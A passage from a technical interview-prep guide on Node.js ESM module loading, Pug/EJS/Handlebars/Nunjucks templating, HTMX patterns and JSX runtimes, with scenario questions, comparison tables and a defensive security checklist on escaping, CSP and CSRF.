  tr(
    hx-get=`/incidents?page=${nextPage}`
    hx-trigger="revealed"
    hx-swap="afterend"
  )
    td(colspan="5") Loading more incidents...
```

#### 3. Server-Driven Client Events (`HX-Trigger` Response Header)
When `POST /incidents/:id/resolve` succeeds, the Express server can attach a JSON header:
```js
res.setHeader(
  'HX-Trigger',
  JSON.stringify({ showToast: { message: `Incident ${target.id} resolved!`, level: 'success' } })
);
```
And a single tiny listener in `base.pug` displays a toast notification whenever *any* HTMX endpoint emits `showToast`:
```js
document.body.addEventListener('showToast', (evt) => {
  renderToast(evt.detail.message, evt.detail.level);
});
```

---

### 9.4 Template Precompilation & Caching Internals

| Engine | Production Caching | Browser Precompilation |
| --- | --- | --- |
| **Pug** | `app.enable('view cache')` caches compiled `fn(locals)` in Express | `pug.compileClient(source)` outputs standalone JS function (~small runtime) |
| **EJS** | `cache: true` caches compiled JS function in `ejs.cache` (LRU) | `ejs.compile(str, { client: true })` |
| **Handlebars** | Compile once at startup (`const tpl = Handlebars.compile(src)`) | `handlebars -p` compiles `.hbs` -> `.js`; ship tiny `handlebars.runtime.js` (no parser!) |
| **Nunjucks** | `noCache: false` (default in prod) caches compiled templates | `nunjucks-precompile` compiles `.njk` -> `.js`; ship `nunjucks-slim.js` |

---

## 10. Staff/Principal Interview Scenarios (Scenarios 39–53)

#### Scenario 39 (Advanced — Modules): `package.json` Subpath `"imports"` (`#internal/*`)
- **Question:** How do you create clean internal module aliases (like `#db/pool` instead of `../../../db/pool.mjs`) in pure Node.js ESM without Webpack, Babel, or TypeScript path-mapping hacks?
- **Answer:** Use Node.js **Subpath Imports** (`"imports"` in `package.json`, keys must start with `#`):
  ```json
  {
    "imports": {
      "#db/*": "./src/db/*.mjs",
      "#config": "./src/config/index.mjs"
    }
  }
  ```
  `import { pool } from '#db/pool';` works natively in Node.js, Vitest, TypeScript (`NodeNext`), and Vite with zero build plugins!

#### Scenario 40 (Advanced — Modules): Dynamic `import()` for Code Splitting & Lazy Feature Loading
- **Symptom:** A CLI or Express server imports heavy `pdfkit` / `xlsx` libraries at startup, adding 400ms cold-start latency even on routes that never export PDFs.
- **Root Cause:** Static `import` at top-level always loads and evaluates the entire dependency graph at startup.
- **Fix:** Use dynamic `import()` inside the specific export route handler:
  ```js
  export async function exportReportHandler(req, res) {
    const { default: PDFDocument } = await import('pdfkit');
    // Only loaded into memory when /export-pdf is actually called!
  }
  ```

#### Scenario 41 (Advanced — Modules): Node.js `module.register()` Loader Hooks (`--import`)
- **Question:** How do modern tools like `tsx`, `ts-node/esm`, OpenTelemetry, and Sentry instrument ESM modules in Node 20+ when `require.extensions` doesn't work for ESM?
- **Answer:** Node 20+ replaced the deprecated `--loader` flag with **`module.register()`** invoked via `--import ./register-hooks.mjs`. It runs customization hooks (`resolve`, `load`) on a dedicated off-thread worker so transpilers (TS/JSX) and APM tracers can intercept and transform `.mts`/`.mjs` source code cleanly before V8 compiles it.

#### Scenario 42 (Advanced — Modules): `import.meta.url` vs. `process.cwd()` for Reading Assets
- **Symptom:** `fs.readFileSync('./templates/email.pug')` works when running `node src/server.mjs` from the project root, but crashes with `ENOENT` when a systemd service or cron job runs `node /opt/app/src/server.mjs` from `/`.
- **Root Cause:** Relative paths passed to `fs` resolve against `process.cwd()` (the caller's working directory), *not* the directory containing `server.mjs`.
- **Fix:** Always resolve relative to the module itself: `new URL('./templates/email.pug', import.meta.url)` (Node's `fs.readFileSync` accepts `URL` objects directly!).

#### Scenario 43 (Advanced — Modules): Browser `<script type="module">` vs. Classic `<script defer>`
- **Question:** What happens automatically when you write `<script type="module" src="/app.mjs"></script>` in HTML?
- **Answer:**
  1. It **defers execution** automatically until HTML parsing finishes (like `defer`).
  2. It runs in **strict mode (`'use strict'`)** automatically.
  3. Top-level variables are **scoped to the module** (never polluting `window`).
  4. It is fetched with **CORS enabled** (`crossorigin` required for cross-origin scripts).

#### Scenario 44 (Advanced — Pug): `&attributes(attributes)` in Mixins for Forwarding `hx-*` / `aria-*`
- **Question:** How do you build a reusable Pug `+actionButton('Resolve')` mixin that accepts arbitrary HTMX or ARIA attributes (`hx-post="..."`, `aria-label="..."`) without hardcoding every attribute parameter?
- **Answer:** Use Pug's implicit `attributes` object with `&attributes(attributes)`:
  ```pug
  mixin actionButton(label)
    button.btn(type="button")&attributes(attributes)= label

  //- Usage:
  +actionButton('Resolve')(hx-post="/incidents/1/resolve", aria-label="Resolve INC-1")
  ```

#### Scenario 45 (Advanced — Pug): `case / when` Fallthrough vs. Explicit `break`
- **Symptom:** A Pug `case inc.severity` block renders the wrong badge when `when 'SEV-1'` falls through into `when 'SEV-2'`.
- **Root Cause:** Pug's `case` / `when` supports intentional fallthrough when a `when` has an empty body (`when 'SEV-1'`, `when 'SEV-2'\n span High`), and does **not** fall through when a `when` has a body (unlike JS `switch`, which requires `break`).

#### Scenario 46 (Advanced — Nunjucks): `{% call %}` Macro Blocks for Reusable Card Wrappers
- **Question:** How do you pass an arbitrary block of HTML *children* into a Nunjucks macro (similar to React `props.children` or Vue `<slot />`)?
- **Answer:** Use `caller()` inside the macro and `{% call ... %}` at the call site:
  ```njk
  {% macro panel(title) %}
    <section class="panel">
      <header>{{ title }}</header>
      <div class="panel-body">{{ caller() }}</div>
    </section>
  {% endmacro %}

  {% call panel("Active Alerts") %}
    <p>3 critical incidents require triage.</p>
  {% endcall %}
  ```

#### Scenario 47 (Advanced — HTMX): Preserving Video/Audio/Iframe State Across Swaps (`hx-preserve`)
- **Symptom:** Navigating with `hx-boost="true"` or swapping a dashboard header restarts a playing `<audio>` stream or resets an `<input>` focus.
- **Root Cause:** Replacing the parent DOM subtree destroys and recreates child elements.
- **Fix:** Add `hx-preserve="true"` and a stable `id` on the element (`<audio id="live-alert-audio" hx-preserve="true">`). HTMX moves the exact existing DOM node into the newly swapped tree without interrupting playback.

#### Scenario 48 (Advanced — HTMX): Inheritance Control with `hx-disinherit`
- **Symptom:** Putting `hx-confirm="Are you sure?"` or `hx-target="#main"` on a parent `<div>` accidentally applies it to a child search `<input>` inside that `<div>`.
- **Root Cause:** Most `hx-*` attributes (`hx-target`, `hx-swap`, `hx-confirm`, `hx-headers`, `hx-boost`) **inherit down the DOM tree** by default!
- **Fix:** Use `hx-disinherit="*"` (or `hx-disinherit="hx-confirm hx-target"`) on the child container to stop inheritance.

#### Scenario 49 (Advanced — HTMX): `hx-vals` vs. `hx-include` for Sending Extra Parameters
- **Question:** When clicking an HTMX button, how do you send both a static JSON value *and* the value of another `<select>` input outside the form?
- **Answer:**
  - `hx-vals='{"source": "triage-queue"}'` (or `js:{ timestamp: Date.now() }`) injects extra key/value pairs into the request.
  - `hx-include="#severity-filter"` serializes matching external form controls into the request payload.

#### Scenario 50 (Advanced — HTMX): Securing `hx-vals="js:..."` & `hx-on::*` Under Strict CSP
- **Symptom:** Enabling a strict `Content-Security-Policy: script-src 'self'` breaks `hx-vals="js:{...}"` and `hx-on:click="alert(1)"`.
- **Root Cause:** Inline `js:` expressions and `hx-on:*` attributes evaluate strings as JavaScript (`eval`-like behavior), which strict CSP blocks.
- **Fix:** Avoid `js:` in `hx-vals` and `hx-on:*`; attach standard event listeners in your external `.mjs` bundle (`htmx.on(...)`) and set `htmx.config.allowEval = false`.

#### Scenario 51 (Advanced — JSX/TSX): React `<Fragment>` (`<>...</>`) vs. Wrapper `<div>` in Tables
- **Symptom:** Returning `<div><td>A</td><td>B</td></div>` from a JSX `<RowCells />` component breaks HTML table layout (`<div>` is invalid directly inside `<tr>`).
- **Root Cause:** HTML tables require `<td>`/`<th>` as direct children of `<tr>`.
- **Fix:** Wrap in a Fragment (`<><td>A</td><td>B</td></>` or `<Fragment key={id}>...</Fragment>` when inside `.map()`), which renders zero wrapper DOM nodes.

#### Scenario 52 (Advanced — Cross-Engine): Choosing Between HTMX + Pug/Nunjucks vs. React/Vue SPA
- **Question:** A product manager asks: "Should we build our internal Admin Portal with **React/Vue SPA** or **Express/Spring + Pug/Thymeleaf + HTMX**?" How do you decide?
- **Answer:**
  - Choose **HTMX + Pug/Nunjucks/Thymeleaf** when the app is **CRUD/table/form-heavy**, server-rendered, SEO/first-load speed matters, and the team is primarily backend (Node/Java/Python) wanting zero SPA state-sync complexity.
  - Choose **React/Vue SPA** when the app requires **rich client-side interactivity** (drag-and-drop canvas, offline-first IndexedDB, complex multi-panel real-time spreadsheets, or shared mobile/web state).

#### Scenario 53 (Advanced — Cross-Engine): Content Negotiation & Graceful Degradation with HTMX
- **Question:** How does a well-designed Express/Spring HTMX endpoint serve human browsers, HTMX partial swaps, and JSON API consumers cleanly?
- **Answer:** Check `req.get('HX-Request') === 'true'` first to return the HTML partial; check `req.accepts(['html', 'json'])`: return full-page Pug/Nunjucks HTML for browsers, or JSON for API clients—all while setting `Vary: HX-Request, Accept` so caches never mix representations.

---

## 11. Quick-Reference Decision Matrices & Mastery Checklist

### 11.1 JavaScript Module Extension Matrix (`.js` vs. `.mjs` vs. `.cjs`)

| File Extension | `package.json` `"type"` | How Node.js Loads It | Use When... |
| --- | --- | --- | --- |
| **`.mjs`** | Any (or omitted) | **Always ESM** (`import`/`export`) | Explicit ESM files in a mixed or legacy CJS repo |
| **`.cjs`** | Any (or omitted) | **Always CJS** (`require`/`module.exports`) | Legacy config files (`jest.config.cjs`, `postcss.config.cjs`) in an `"type": "module"` repo |
| **`.js`** | `"module"` | **ESM** | Modern ESM-first Node.js / Vite projects |
| **`.js`** | `"commonjs"` or omitted | **CommonJS** | Legacy Node.js apps or CJS-first libraries |

### 11.2 HTML Alternatives Comparison Matrix

| Technology | Syntax Style | Auto-Escapes XSS? | Layout Inheritance | Client JS Required | Best Fit |
| --- | --- | --- | --- | --- | --- |
| **Pug** | Indentation-based | Yes (`=` / `#{}`); **NOT** `!=` / `!{}` | Yes (`extends`/`block`) + Mixins | 0 KB | Express/Node SSR teams loving concise markup |
| **EJS** | HTML + `<% ... %>` | Yes (`<%=`); **NOT** `<%-` | Partial `include()` only | 0 KB | Teams wanting zero new syntax (HTML + raw JS) |
| **Handlebars** | HTML + `{{ ... }}` | Yes (`{{}}`); **NOT** `{{{}}}` | Partials + Helpers | 0 KB (or tiny runtime) | Email templates, CMS/designer-editable templates |
| **Nunjucks** | HTML + `{% ... %}` | Yes (if `autoescape: true`); **NOT** `\| safe` | Yes (`{% extends %}`) + Macros + Async | 0 KB | Complex SSR portals needing Jinja2 power |
| **HTMX** | HTML attributes (`hx-*`) | Depends on server engine | Works with any server engine | ~14 KB gz | Interactive server-driven portals without SPA overhead |
| **JSX / TSX** | XML-in-JS/TS | Yes (`{expr}`); **NOT** `dangerouslySetInnerHTML` | Component composition | 0 KB (server JSX) or React/Vue runtime | Type-safe UI components (client SPAs or Hono SSR) |

---

### Mastery Checklist
- [ ] Can you trace Node.js CommonJS `Module._compile` IIFE wrapping vs. ESM's 3-phase (Construction -> Instantiation -> Evaluation) loader?
- [ ] Can you explain **live read-only bindings** in `.mjs` vs. **value copies** in `.cjs`?
- [ ] Can you configure `"exports"` in `package.json` for dual CJS/ESM publishing without triggering the Dual-Package Hazard?
- [ ] Can you spot XSS traps across all 5 HTML engines (`!{}` in Pug, `<%-` in EJS, `{{{}}}` in Handlebars, `| safe` in Nunjucks, `dangerouslySetInnerHTML` in JSX)?
- [ ] Can you build an HTMX partial endpoint with `HX-Request`, `Vary: HX-Request`, `hx-swap="outerHTML"`, and `hx-swap-oob="true"`?

---

## 12. Deep-Dive Code Walkthroughs: ESM Live Bindings, Pug Compiler Output, Fastify + Nunjucks & Import Maps

### 12.1 Runnable Lab: ESM Live Bindings vs. CJS Value Copies

Run these two tiny examples in Node.js to observe the exact memory-model difference between `.mjs` and `.cjs`:

```js
// counter.cjs (CommonJS)
let count = 0;
function increment() {
  count += 1;
}
module.exports = { count, increment };
```
```js
// test-cjs.cjs
const { count, increment } = require('./counter.cjs');
console.log('Before:', count); // 0
increment();
console.log('After:', count);  // 0! (Destructured `count` is a copied primitive!)
```

Now compare with ES Modules:
```js
// counter.mjs (ES Module)
export let count = 0;
export function increment() {
  count += 1;
}
```
```js
// test-mjs.mjs
import { count, increment } from './counter.mjs';
console.log('Before:', count); // 0
increment();
console.log('After:', count);  // 1! (`count` is a live read-only binding to counter.mjs!)
```

---

### 12.2 Under the Hood: What Pug Actually Compiles Your Template Into

When Pug compiles:
```pug
p.greeting Hello, #{user.name}!
```
Its code generator (`pug-code-gen`) emits a pure JavaScript function equivalent to:
```js
function template(locals) {
  var pug_html = '';
  var pug_mixins = {};
  var pug_interp;
  var locals_for_with = locals || {};
  (function (user) {
    pug_html =
      pug_html +
      '<p class="greeting">Hello, ' +
      pug_escape(null == (pug_interp = user.name) ? '' : pug_interp) +
      '!</p>';
  }).call(this, 'user' in locals_for_with ? locals_for_with.user : typeof user !== 'undefined' ? user : undefined);
  return pug_html;
}
```
**Two critical insights from reading the compiled output:**
1. Every `#{...}` and `=` interpolation is wrapped in `pug_escape(...)` at compile time—unless you used `!{...}` or `!=`, which omits `pug_escape(...)`.
2. In production (`cache: true`), Express holds this compiled JS `template(locals)` function in memory, so rendering a page is just fast V8 string concatenation!

---

### 12.3 Alternative Stack: Fastify + Native ESM (`.mjs`) + Nunjucks + HTMX

If you prefer **Fastify** (higher throughput + schema validation) and **Nunjucks** (Jinja2 syntax) over Express + Pug:

```js
// fastify-server.mjs
import Fastify from 'fastify';
import fastifyView from '@fastify/view';
import nunjucks from 'nunjucks';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = dirname(fileURLToPath(import.meta.url));
const fastify = Fastify({ logger: true });

// Configure Nunjucks with autoescape enabled and prod caching
const njkEnv = nunjucks.configure(join(__dirname, 'views'), {
  autoescape: true,
  noCache: process.env.NODE_ENV !== 'production',
});

// Custom Nunjucks filter
njkEnv.addFilter('badgeClass', (sev) => (sev === 'SEV-1' ? 'badge--crit' : 'badge--ok'));

await fastify.register(fastifyView, {
  engine: { nunjucks },
  root: join(__dirname, 'views'),
});

const incidents = [
  { id: 'INC-201', title: 'Auth Token Clock Skew', severity: 'SEV-1', status: 'OPEN' },
];

fastify.get('/incidents', async (req, reply) => {
  reply.header('Vary', 'HX-Request');
  const template = req.headers['hx-request'] === 'true'
    ? 'partials/incident-rows.njk'
    : 'incidents/index.njk';
  return reply.view(template, { incidents });
});

await fastify.listen({ port: 3001, host: '0.0.0.0' });
```

---

### 12.4 Browser Import Maps (`<script type="importmap">`) — Zero-Bundler Native ESM

Modern browsers support **Import Maps** natively, letting you use bare module specifiers (`import htmx from 'htmx.org'`) in `.mjs` browser scripts *without* Webpack, Vite, or Rollup:

```html
<!DOCTYPE html>
<html lang="en">
  <head>
    <script type="importmap">
      {
        "imports": {
          "htmx.org": "/vendor/htmx-2.0.4.esm.js",
          "app/": "/js/modules/"
        }
      }
    </script>
    <script type="module">
      import htmx from 'htmx.org';
      import { initShortcuts } from 'app/shortcuts.mjs';
      initShortcuts(htmx);
    </script>
  </head>
</html>
```
Every modern browser (Chrome, Edge, Firefox, Safari) resolves `'htmx.org'` and `'app/shortcuts.mjs'` natively over HTTP/2!

---

## 13. Additional Real-World Interview Scenarios (Scenarios 54–71)

#### Scenario 54 (Intermediate — Modules): Browser `import.meta.env` vs. Node.js `process.env`
- **Symptom:** Running a shared `.mjs` config file in Node.js throws `TypeError: Cannot read properties of undefined (reading 'VITE_API_URL')` on `import.meta.env.VITE_API_URL`.
- **Root Cause:** `import.meta.env` is a **Vite bundler convention** (statically replaced at build time), *not* part of the ECMAScript standard or Node.js! Node.js uses `process.env` (and `process.loadEnvFile()` in Node 20.12+ / `--env-file=.env`).
- **Fix:** Guard environment reads (`const apiUrl = import.meta.env?.VITE_API_URL ?? process.env.API_URL;`) in isomorphic utilities.

#### Scenario 55 (Intermediate — Modules): Node 22 `require(esm)` vs. Top-Level `await`
- **Question:** In Node 22.12+, `require('./helper.mjs')` works without `ERR_REQUIRE_ESM`! When does `require(esm)` *still* fail?
- **Answer:** Synchronous `require(esm)` fails with `ERR_REQUIRE_ASYNC_MODULE` whenever the target ESM module (or any of its transitive ESM dependencies) contains **top-level `await`**, because `require()` cannot pause synchronously for an async Promise.

#### Scenario 56 (Intermediate — Modules): Web Workers with ES Modules (`{ type: 'module' }`)
- **Symptom:** Creating `new Worker('/workers/parser.js')` fails with `SyntaxError: Cannot use import statement outside a module` inside `parser.js`.
- **Root Cause:** Browser `Worker` defaults to classic script mode (`importScripts()`) unless explicitly opted into ESM.
- **Fix:** Pass `{ type: 'module' }`: `new Worker(new URL('./parser.mjs', import.meta.url), { type: 'module' })`.

#### Scenario 57 (Intermediate — Pug): Empty List Clause (`each ... else`) in Pug
- **Question:** How does Pug simplify rendering a fallback message when an array is empty without wrapping `each` in an extra `if`?
- **Answer:** Pug's `each` loop has a built-in `else` clause:
  ```pug
  ul
    each inc in incidents
      li= inc.title
    else
      li.muted No incidents found.
  ```

#### Scenario 58 (Intermediate — Pug): Iterating Objects (`each val, key in obj`)
- **Question:** How do you iterate over key/value pairs of a plain JavaScript object in Pug?
- **Answer:** `each val, key in metadata` works directly on both Arrays (`item, index`) and Objects (`value, key`).

#### Scenario 59 (Intermediate — EJS): Custom Delimiter (`?` vs `%`) for Generating EJS Templates
- **Question:** You need an EJS template to generate *another* EJS template (or HTML containing `<%` examples) without the outer EJS pass executing the inner tags. How do you solve this?
- **Answer:** Configure a custom `delimiter` (`ejs.render(str, data, { delimiter: '?' })` so tags become `<? if (x) { ?>`) or escape literal tags with `<%%` (`<%%= foo %>` outputs `<%= foo %>`).

#### Scenario 60 (Intermediate — Handlebars): Accessing Loop Metadata (`@index`, `@first`, `@last`) & Parent Scope (`../`)
- **Symptom:** Inside `{{#each incidents}}`, referencing `{{globalStatus}}` from the outer object prints nothing!
- **Root Cause:** `{{#each}}` changes the evaluation context (`this`) to the current array item.
- **Fix:** Climb up to the parent context using `{{../globalStatus}}` (or `{{@root.globalStatus}}`), and use `{{@index}}`, `{{@first}}`, `{{@last}}` for loop metadata.

#### Scenario 61 (Intermediate — Nunjucks): Whitespace Control (`{%- ... -%}`)
- **Symptom:** Rendering inline `<span>` badges inside a `{% for %}` loop introduces unwanted spaces between elements in generated emails/HTML.
- **Root Cause:** Newlines and indentation around `{% for %}` and `{% endfor %}` are preserved in the output by default.
- **Fix:** Add dashes `{%- for tag in tags -%}` to strip leading/trailing whitespace around the tag.

#### Scenario 62 (Intermediate — HTMX): `hx-select` & `hx-select-oob` for Progressive Enhancement Without Separate Partial Routes
- **Question:** How can HTMX reuse a standard full-page route (`GET /incidents`) and extract *only* `#incident-table` on the client if you don't want to branch on `HX-Request` on the server?
- **Answer:** Add `hx-select="#incident-table"` on the triggering element (`<input hx-get="/incidents" hx-target="#incident-table" hx-select="#incident-table" hx-swap="outerHTML">`). HTMX parses the full HTML response, plucks `#incident-table` out, and swaps only that element! (Tradeoff: sends more bytes over the wire than a dedicated server partial, but simplifies legacy backends.)

#### Scenario 63 (Intermediate — HTMX): File Uploads with Progress Bar (`hx-encoding="multipart/form-data"`)
- **Question:** How do you upload a file with a live progress bar in HTMX without writing manual `FormData` + `fetch` code?
- **Answer:** Set `hx-encoding="multipart/form-data"` on the `<form hx-post="/upload">` and listen to `htmx:xhr:progress` (`evt.detail.loaded / evt.detail.total * 100`) to update a `<progress>` element!

#### Scenario 64 (Intermediate — HTMX): Preventing Sensitive PII Caching in Browser History (`hx-history="false"`)
- **Symptom:** After a support agent logs out, hitting Browser Back briefly flashes a cached snapshot of a customer's PII dashboard from HTMX's localStorage history cache!
- **Root Cause:** When `hx-push-url="true"` is used, HTMX snapshots the DOM into `localStorage` (`htmx-history-cache`) for instant Back/Forward restoration.
- **Fix:** Add `hx-history="false"` on sensitive pages/containers (or set `htmx.config.historyCacheSize = 0` globally) so HTMX never stores sensitive DOM snapshots in `localStorage`.

#### Scenario 65 (Intermediate — HTMX): `hx-confirm` vs. Native `<dialog>` Confirmation
- **Question:** `hx-confirm="Delete incident?"` uses the browser's blocking `window.confirm()` popup. How do you replace it with a styled HTML `<dialog>` modal?
- **Answer:** Listen to `htmx:confirm` (`evt.preventDefault()`), open your `<dialog>`, and when the user clicks "Confirm", call `evt.detail.issueRequest(true)` to resume the paused HTMX request!

#### Scenario 66 (Advanced — HTMX): Real-Time Updates via Server-Sent Events (`sse-connect`) vs. Polling (`every 5s`)
- **Question:** When building a live incident feed in HTMX, when should you use `hx-trigger="every 5s"` vs. the HTMX SSE extension (`sse-connect="/events"`)?
- **Answer:**
  - Use **`hx-trigger="every 5s"`** for simple, low-frequency dashboards (easy to scale statelessly behind any load balancer; pair with `HX-Stop-Polling` HTTP `286` status to stop polling when a job finishes!).
  - Use **`sse-connect`** (Server-Sent Events) when sub-second push updates are needed over a single persistent HTTP connection (`text/event-stream`) where the server pushes HTML fragments directly into `sse-swap="incidentUpdated"`.

#### Scenario 67 (Advanced — HTMX): HTTP Status `286` to Stop `every Xs` Polling
- **Question:** A background report export job polls `<div hx-get="/jobs/42" hx-trigger="every 2s">`. How does the server tell HTMX to stop polling once the job is `COMPLETED`?
- **Answer:** Return HTTP status **`286`** with the final completed HTML fragment—HTMX treats `286` as a special signal to swap the content and **cancel all future polling** on that element!

#### Scenario 68 (Advanced — JSX/TSX): JSX `PropsWithChildren` & Discriminated Union Props
- **Question:** How do you enforce in TSX that a `<Button>` component accepts *either* `href` (renders `<a>`) *or* `onClick` (renders `<button>`), but never both?
- **Answer:** Use a TypeScript discriminated union:
  ```tsx
  type LinkProps = { href: string; onClick?: never };
  type ActionProps = { href?: never; onClick: () => void };
  type ButtonProps = (LinkProps | ActionProps) & { label: string };
  ```

#### Scenario 69 (Advanced — Modules): `import` Assertions vs. `with { type: 'json' }` Import Attributes
- **Symptom:** Older Node 18 code using `import cfg from './cfg.json' assert { type: 'json' }` throws `SyntaxError: Unexpected identifier 'assert'` in Node 22 / modern Chrome!
- **Root Cause:** TC39 renamed `assert` to `with` (**Import Attributes**): `import cfg from './cfg.json' with { type: 'json' };`.
- **Fix:** Replace `assert` with `with` across all `.mjs`/`.ts` files (or use `createRequire` / `fs.readFile` + `JSON.parse`).

#### Scenario 70 (Advanced — Modules): `NODE_OPTIONS="--import ..."` vs. Programmatic `node:module`
- **Question:** How do you load `.env` or OpenTelemetry tracing *before* any ES Module top-level imports execute in Node.js?
- **Answer:** Remember that in ESM, all `import`s are hoisted and evaluated **before** the importing file's body runs—so `import './tracing.mjs'` at line 1 might still run *after* sibling imports if not careful, or `dotenv.config()` in `server.mjs` runs *after* `db.mjs` is already evaluated! Always preload instrumentation/env via CLI flags: `node --env-file=.env --import ./src/otel.mjs src/server.mjs`.

#### Scenario 71 (Advanced — Cross-Cutting): Combining ESM `.mjs` + Pug/JSX + HTMX + Alpine.js (The AHA / HATEOAS Stack)
- **Question:** What do you do when an HTMX + Pug page needs a tiny bit of purely client-side interactivity (like toggling a dropdown menu or copying an Incident ID to clipboard) without bringing in React or Vue?
- **Answer:** Pair **HTMX** (for server communication & DOM swapping) with **Alpine.js** (~15 KB, declarative `x-data="{ open: false }"` attributes directly in Pug/HTML) or tiny **vanilla `.mjs` Web Components**. Server state stays in Express/Pug/HTMX; ephemeral UI state stays in `x-data`—giving you SPA-level polish at a fraction of the complexity and bundle size!

---

## 14. ESM Resolution Algorithm, Security Hardening & JSX Runtime Comparison

### 14.1 Node.js ESM Resolution Algorithm (How `import 'pkg/sub'` Resolves)

When Node.js executes `import { x } from 'pkg/sub'` inside `/app/src/server.mjs`, it runs a strict, deterministic resolution algorithm (unlike CJS's forgiving directory/extension guessing):

1. **URL Check:** Is the specifier a `file:`, `node:`, or `data:` URL? (`import fs from 'node:fs/promises'` bypasses `node_modules` completely and loads Node's built-in module directly.)
2. **Relative Path (`./` or `../`):** Must include an **exact file extension** (`.mjs`, `.js`, `.cjs`, `.json`). No implicit `/index.js` or `.js` appending!
3. **Subpath Import (`#...`):** Looks up `"imports"` in the nearest `package.json` (`#db/pool` -> `./src/db/pool.mjs`).
4. **Bare Specifier (`pkg` or `pkg/sub`):**
   - Walks up `node_modules/` directories to find `node_modules/pkg/package.json`.
   - If `package.json` has `"exports"`:
     - Matches `"."` (for `'pkg'`) or `"./sub"` (for `'pkg/sub'`) against conditions in **exact key order** (`["node", "import", "default"]`).
     - If not matched in `"exports"`, immediately throws `ERR_PACKAGE_PATH_NOT_EXPORTED`.
   - If `package.json` has *no* `"exports"`: falls back to `"main"` (for `'pkg'`) or literal file path (for `'pkg/sub'`).
5. **Format Determination (`ESM_FILE_FORMAT`):**
   - `.mjs` -> ESM
   - `.cjs` -> CommonJS
   - `.js` -> ESM if nearest `package.json` has `"type": "module"`, else CommonJS.

> **Key Rule on `"exports"` Condition Order:**
> Node.js evaluates condition keys **top-to-bottom** and stops at the first match!
> Always put specific conditions **before** `"default"`, and `"types"` **first** inside nested objects:
> ```json
> "exports": {
>   ".": {
>     "import": { "types": "./dist/index.d.mts", "default": "./dist/index.mjs" },
>     "require": { "types": "./dist/index.d.cts", "default": "./dist/index.cjs" }
>   }
> }
> ```
> If you accidentally put `"default"` first, `"import"` and `"require"` are never reached!

---

### 14.2 Production Security Hardening Checklist (ESM + Pug/EJS/Nunjucks + HTMX)

- [ ] **CSP with Nonce (`helmet`):** Generate a per-request cryptographic nonce in Express middleware (`res.locals.cspNonce = crypto.randomBytes(16).toString('base64')`), pass it to `helmet.contentSecurityPolicy`, and attach `nonce=cspNonce` to any inline `<script>` in `base.pug`.
- [ ] **Disable `htmx.config.allowEval`:** Set `htmx.config.allowEval = false` so `hx-vals="js:..."` and inline `hx-on` strings cannot run under strict CSP.
- [ ] **Always send `Vary: HX-Request`:** Prevent CDNs and browser caches from serving partial HTML fragments on full-page browser navigations.
- [ ] **Protect PII with `hx-history="false"`:** Prevent HTMX from snapshotting sensitive admin/medical/financial screens into `localStorage`.
- [ ] **Audit Unescaped Output:** Run CI `rg` checks for `!{`, `!=` (Pug), `<%-` (EJS), `{{{` (Handlebars), `| safe` (Nunjucks), and `dangerouslySetInnerHTML` (JSX) to ensure every single occurrence is wrapped in `sanitizeHtml()` / `DOMPurify.sanitize()`.
- [ ] **CSRF Token on Mutating HTMX Requests:** Attach `X-CSRF-Token` via `htmx:configRequest` and verify it on all `POST`/`PUT`/`PATCH`/`DELETE` Express routes.

---

### 14.3 Comparing JSX Runtimes (Client VDOM vs. Server HTML)

| JSX Runtime | `jsxImportSource` | Output Type | Best Use Case |
| --- | --- | --- | --- |
| **React 19** | `react` | Virtual DOM Fiber Elements | Interactive client SPAs & Next.js RSC |
| **Preact** | `preact` | Lightweight (~3 KB) VDOM | Performance-critical widgets & embeds |
| **Hono JSX** | `hono/jsx` | Escaped HTML strings on server (or client DOM) | Type-safe SSR + HTMX APIs on Node/Edge |
| **KitaJS HTML** | `@kitajs/html` | **Zero-VDOM raw HTML string concatenation** | Ultra-fast type-safe Express/Fastify SSR |

---

## 15. Deep-Dive Scenarios (Scenarios 72–83)

#### Scenario 72 (Intermediate — Modules): `import` Hoisting Side-Effect Order Trap
- **Symptom:** Developer writes:
  ```js
  import 'dotenv/config';
  import { db } from './db.mjs'; // reads process.env.DATABASE_URL at top-level!
  ```
  Wait—this works *only* because `dotenv/config` is an import. What if they wrote:
  ```js
  import dotenv from 'dotenv';
  dotenv.config();
  import { db } from './db.mjs'; // FAILS! process.env.DATABASE_URL is undefined!
  ```
- **Root Cause:** In ESM, **all static `import` declarations are hoisted** and their module graphs are evaluated *before* any code in the importing file (`dotenv.config()`) executes!
- **Fix:** Either `import 'dotenv/config'` (side-effect import), pass `--env-file=.env` to Node 20+, or initialize `db` lazily inside an `initDb()` function.

#### Scenario 73 (Intermediate — Modules): `"exports"` `"default"` Ordering Bug
- **Symptom:** A library's `package.json` has `"exports": { ".": { "default": "./dist/index.cjs", "import": "./dist/index.mjs" } }`, and ESM consumers still load `index.cjs`!
- **Root Cause:** Node.js matches `"exports"` keys in insertion order. `"default"` matches *everything*, so putting `"default"` before `"import"` short-circuits before `"import"` is ever checked.
- **Fix:** Always place `"default"` **last** in every conditional export block.

#### Scenario 74 (Intermediate — Modules): Running TypeScript ESM (`ts-node` vs `tsx` vs Node 22 `--experimental-strip-types`)
- **Question:** Why does `ts-node` frequently fail on `"type": "module"` repos, and what are the modern alternatives?
- **Answer:** `ts-node` relies on CJS hooks by default and requires finicky `--loader ts-node/esm` flags across Node versions. Modern teams use **`tsx`** (`npx tsx src/server.ts`, powered by esbuild + `module.register()`), **`vitest`**, or **Node 22.6+ native type stripping** (`node --experimental-strip-types src/server.ts`, enabled by default in Node 23.6+), which runs TypeScript directly when erasable syntax is used!

#### Scenario 75 (Intermediate — Pug): `include` Relative Paths vs. `basedir`
- **Symptom:** Deeply nested partials (`views/admin/incidents/modals/edit.pug`) break when refactored because `include ../../../partials/btn.pug` is brittle.
- **Root Cause:** Relative `include` paths resolve from the current `.pug` file's directory.
- **Fix:** Configure `app.locals.basedir = join(__dirname, 'views')` in Express, then use root-relative includes anywhere: `include /partials/btn.pug`.

#### Scenario 76 (Intermediate — Pug): Mixin Default Parameters & Rest Arguments (`...items`)
- **Question:** How do you write a Pug mixin with default options and variable-length arguments?
- **Answer:** Pug mixins are compiled to JS functions, so standard ES default params and rest syntax work:
  ```pug
  mixin alertBox(title, level = 'info', ...tags)
    .alert(class=`alert--${level}`)
      strong= title
      each tag in tags
        span.tag= tag
  ```

#### Scenario 77 (Intermediate — EJS): `async: true` Option & Express `res.render`
- **Symptom:** Adding `await fetchSomething()` inside an EJS template throws `SyntaxError: await is only valid in async functions`.
- **Root Cause:** EJS compiles templates to synchronous functions by default.
